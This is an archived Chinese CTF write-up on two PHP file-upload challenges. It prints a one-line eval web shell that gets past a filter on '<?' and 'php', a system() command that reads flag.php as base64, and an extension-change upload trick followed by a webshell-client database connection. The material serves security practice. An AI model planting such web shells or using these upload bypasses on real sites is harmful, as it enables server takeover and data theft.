---
title: php文件上传
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2019/12/03/%E4%B9%8B%E5%89%8D%E7%9A%84/php%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0
published_at: '2019-12-03'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: 题目描述 过滤了<? 和php 使用 <script language='PhP'>@eval($POST['cmd']);</script> 读取flag即可，有时候system函数无回显可以加上base64 cmd=system("cat
  ../flag.php | base64");然后解码即可 首先文件上传，抓...
license: 版权归原作者所有
content_hash: sha256:13f81bab19d659131cef9a07b7d572b0e67d14ef3bf19be2586ef716f09dcaa6
---

> **原文标题**：php文件上传
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2019/12/03/%E4%B9%8B%E5%89%8D%E7%9A%84/php%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0>
> **发布日期**：2019-12-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

#### “百度杯”CTF比赛 2017 九月场-upload

题目描述

```
想怎么传就怎么传，就是这么任性。
tips:flag在flag.php中
```

过滤了`<?` 和`php`
使用
`<script language='PhP'>@eval($_POST['cmd']);</script>`
读取flag即可，有时候system函数无回显可以加上base64
`cmd=system("cat ../flag.php | base64");`然后解码即可

#### 第三届“百越杯”福建省高校网络空间安全大赛-Do you know upload？

首先文件上传，抓包改后缀即可，然后发现没有flag!!!
但是读取config.php的时候

```php
<?php
error_reporting(0);
session_start();
$servername = "localhost";
$username = "ctf";
$password = "ctfctfctf";
$database = "ctf";

// 创建连接
$conn = mysql_connect($servername,$username,$password) or die(" connect to mysql error");
mysql_select_db($database);
?>
```

然后通过蚁剑连接数据库，获得flag

![img](./images/01.webp)
